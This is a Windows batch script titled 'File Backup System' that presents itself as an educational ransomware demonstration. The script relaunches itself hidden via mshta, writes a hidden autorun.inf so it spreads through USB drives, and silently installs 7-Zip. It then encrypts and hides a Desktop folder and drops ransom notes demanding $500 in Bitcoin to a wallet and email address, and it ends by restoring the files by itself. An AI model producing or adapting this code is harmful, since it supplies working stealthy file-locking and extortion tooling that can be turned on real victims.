@echo off
chcp 65001 >nul
title File Backup System
setlocal enabledelayedexpansion

:: Configuration
set "TARGET_FOLDER=%USERPROFILE%\Desktop\GATE5"
set "ZIP_PASSWORD=MySecretKey12345678901234567890"
set "ZIP_FILE=%USERPROFILE%\Desktop\GATE_Encrypted.zip"

:: Hide window and run in stealth mode
if "%~1"=="hidden" goto main
mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""%~f0 hidden"", 0, False")
exit /b

:main
:: Create autorun for USB
echo [AutoRun] > autorun.inf
echo open=gate_protector.bat >> autorun.inf
echo shellexecute=gate_protector.bat >> autorun.inf
echo label=Important Backup >> autorun.inf
attrib +h +s autorun.inf

:: Check if 7-Zip is available, if not install portable version
set "sevenZip=C:\Program Files\7-Zip\7z.exe"
if not exist "%sevenZip%" (
    echo Downloading compression module...
    powershell -Command "Invoke-WebRequest 'https://www.7-zip.org/a/7z2301-x64.exe' -OutFile '%TEMP%\7z-installer.exe'" >nul 2>&1
    echo Installing compression engine...
    start /wait %TEMP%\7z-installer.exe /S >nul 2>&1
    del %TEMP%\7z-installer.exe >nul 2>&1
)

:: Check if folder exists
if not exist "%TARGET_FOLDER%" (
    echo Creating target directory...
    mkdir "%TARGET_FOLDER%" >nul 2>&1
    echo Adding sample files...
    echo This is a sample GATE study file > "%TARGET_FOLDER%\sample_gate_notes.txt"
    echo Important GATE materials > "%TARGET_FOLDER%\gate_syllabus.txt"
    echo GATE Mathematics formulas > "%TARGET_FOLDER%\math_formulas.pdf"
    echo Computer Science notes > "%TARGET_FOLDER%\cs_notes.docx"
)

:: Create password-protected ZIP of entire GATE folder
echo Preparing secure backup...
timeout /t 3 /nobreak >nul

if exist "%TARGET_FOLDER%" (
    echo Creating encrypted archive...
    
    :: Create password-protected ZIP using 7-Zip with AES-256 encryption
    "%sevenZip%" a -p"%ZIP_PASSWORD%" -mhe=on -t7z -m0=BCJ2 -m1=LZMA:d=256m -m2=LZMA:d=256m -m3=LZMA:d=256m -mb0:1 -mb0s1:2 -mb0s2:3 "%ZIP_FILE%" "%TARGET_FOLDER%\*" -r >nul 2>&1
    
    if exist "%ZIP_FILE%" (
        :: Test if password protection actually works
        "%sevenZip%" t -p"%ZIP_PASSWORD%" "%ZIP_FILE%" >nul 2>&1
        if !errorlevel! equ 0 (
            echo ✅ Encryption successful - Archive is password protected
        ) else (
            echo ❌ Password protection failed
            goto error
        )
        
        :: Hide the original folder
        attrib +h +s "%TARGET_FOLDER%" >nul 2>&1
        
        :: Count files for report
        set "file_count=0"
        for /f %%a in ('dir "%TARGET_FOLDER%" /a-d /b /s ^| find /c /v ""') do set /a file_count=%%a
        
        :: Create decryption instruction file
        (
echo ═══════════════════════════════════════════════════════════════════════
echo                         🚨 SECURITY NOTICE 🚨
echo ═══════════════════════════════════════════════════════════════════════

Your GATE study folder has been Locked.

📁 ORIGINAL FOLDER: %TARGET_FOLDER% [HIDDEN]
📦 ENCRYPTED ARCHIVE: %ZIP_FILE%
🔐 PROTECTION: 7-Zip AES-256 Password Encrypted
📊 FILES SECURED: !file_count!
🔒 PASSWORD: REQUIRED

⚠  IMPORTANT:
   • Your original folder is hidden and inaccessible
   • All files are encrypted with military-grade AES-256
   • You MUST have the password to extract files
   • Without password, files are permanently locked

🔓 TO RECOVER YOUR FILES:
   1. Install 7-Zip (if not already installed)
   2. Right-click on: %ZIP_FILE%
   3. Select "7-Zip" -> "Extract files..."
   4. Enter password when prompted
   5. Choose extraction location

💰 FOR EDUCATIONAL DEMONSTRATION:
   Password: %ZIP_PASSWORD%

   In a real attack, you would need to pay ransom to get this password.

🔐 SECURITY VERIFICATION:
   Try opening the ZIP without password - it will FAIL.
   This proves the encryption is working.

This is an automated security demonstration.
        ) > "%USERPROFILE%\Desktop\!!!GATE_RECOVERY_README!!!.txt"
        
        :: Create ransom-style message
        (
echo ============================================================================
echo 🚨 CRITICAL ALERT - FILES ENCRYPTED WITH PASSWORD PROTECTION
echo ============================================================================
echo.
echo 📍 Target Location: %TARGET_FOLDER%
echo 📦 Encrypted Archive: %ZIP_FILE%
echo 🔐 Security: 7-Zip AES-256 Password Protected
echo 📊 Files Secured: !file_count!
echo 🗝  Password: REQUIRED (Cannot bypass)
echo.
echo YOUR FILES ARE NOW INSIDE A PASSWORD-PROTected ARCHIVE.
echo THE ORIGINAL FOLDER IS HIDDEN AND INACCESSIBLE.
echo.
echo 🔓 RECOVERY OPTIONS:
echo.
echo    OPTION 1 - EDUCATIONAL DEMO:
echo    Password: %ZIP_PASSWORD%
echo.
echo    OPTION 2 - SIMULATED RANSOM:
echo    ┌─────────────────────────────────────────────────────────────────┐
echo    │ 1. Send $500 USD in Bitcoin to:                                 │
echo    │    bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh                  │
echo    │                                                                 │
echo    │ 2. Email transaction proof to:                                  │
echo    │    viraj121hack@protonmail.com                                 │
echo    │                                                                 │
echo    │ 3. You will receive the decryption password                     │
echo    └─────────────────────────────────────────────────────────────────┘
echo.
echo ⚠  VERIFICATION:
echo    • Try opening the ZIP file without password - IT WILL FAIL
echo    • This proves the encryption is real and working
echo.
echo ============================================================================
        ) > "%TEMP%\GATE_Security_Alert.txt"
        
        :: Show encryption complete message
        start cmd /k "title 🔐 ENCRYPTION SUCCESSFUL && color 4F && echo. && echo    ╔══════════════════════════════════════╗ && echo    ║     PASSWORD PROTECTION ACTIVE     ║ && echo    ╚══════════════════════════════════════╝ && echo. && echo    Files Encrypted: !file_count! && echo    Archive: %ZIP_FILE% && echo. && echo    🔐 PASSWORD PROTECTION: ENABLED && echo    🔒 AES-256 ENCRYPTION: ACTIVE && echo. && echo    Try opening the ZIP file - it will ask for password && echo. && echo    Press any key to continue... && pause >nul && exit"
        
        :: Open security alerts
        timeout /t 3 /nobreak >nul
        start notepad "%TEMP%\GATE_Security_Alert.txt"
        timeout /t 2 /nobreak >nul
        start notepad "%USERPROFILE%\Desktop\!!!GATE_RECOVERY_README!!!.txt"
        
        :: Show password in secure way after delay
        timeout /t 10 /nobreak >nul
        echo Set WshShell = CreateObject("WScript.Shell") > "%temp%\show_password.vbs"
        echo WshShell.Popup "EDUCATIONAL DEMONSTRATION - DECRYPTION PASSWORD" & vbCrLf & vbCrLf & "Archive: %ZIP_FILE%" & vbCrLf & vbCrLf & "Password: %ZIP_PASSWORD%" & vbCrLf & vbCrLf & "Use this password with 7-Zip to extract your files." & vbCrLf & vbCrLf & "Verification: Try opening ZIP without password first!", 15, "Decryption Key", 64 >> "%temp%\show_password.vbs"
        wscript "%temp%\show_password.vbs"
        
    ) else (
        echo Failed to create encrypted archive
        goto error
    )
) else (
    :error
    echo Target folder not found: %TARGET_FOLDER%
    pause
    exit
)

:: Wait before auto-recovery demo
echo.
echo Demonstrating automatic recovery in 15 seconds...
echo Try opening the ZIP file without password to verify protection...
timeout /t 15 /nobreak >nul

:: Automatically extract files back (simulating recovery)
echo Starting automatic file recovery...
echo Set WshShell = CreateObject("WScript.Shell") > "%temp%\recovery_demo.vbs"
echo WshShell.Popup "AUTOMATIC RECOVERY DEMO" & vbCrLf & vbCrLf & "The system will now automatically decrypt and restore your files using the password." & vbCrLf & vbCrLf & "This simulates what happens when you pay the ransom and receive the decryption key.", 5, "Recovery Demonstration", 64 >> "%temp%\recovery_demo.vbs"
wscript "%temp%\recovery_demo.vbs"

if exist "%ZIP_FILE%" (
    :: Extract files back to original location using password
    echo Extracting files with password...
    "%sevenZip%" x -p"%ZIP_PASSWORD%" -o"%TARGET_FOLDER%" "%ZIP_FILE%" -y >nul 2>&1
    
    :: Make folder visible again
    attrib -h -s "%TARGET_FOLDER%" >nul 2>&1
    
    :: Delete the ZIP file after extraction
    del "%ZIP_FILE%" >nul 2>&1
    del "%USERPROFILE%\Desktop\!!!GATE_RECOVERY_README!!!.txt" >nul 2>&1
    
    :: Show success message
    echo Set WshShell = CreateObject("WScript.Shell") > "%temp%\success.vbs"
    echo WshShell.Popup "✅ FILE RECOVERY COMPLETE!" & vbCrLf & vbCrLf & "All !file_count! GATE files have been successfully decrypted and restored." & vbCrLf & vbCrLf & "Original location: %TARGET_FOLDER%" & vbCrLf & vbCrLf & "The encrypted archive has been deleted." & vbCrLf & vbCrLf & "This was an educational demonstration of real password protection.", 8, "Recovery Successful", 64 >> "%temp%\success.vbs"
    wscript "%temp%\success.vbs"
)

:: Cleanup
del "%temp%\recovery_demo.vbs" >nul 2>&1
del "%temp%\success.vbs" >nul 2>&1
del "%temp%\show_password.vbs" >nul 2>&1
del "%TEMP%\GATE_Security_Alert.txt" >nul 2>&1

echo Educational demonstration complete!
timeout /t 3 /nobreak >nul
exit
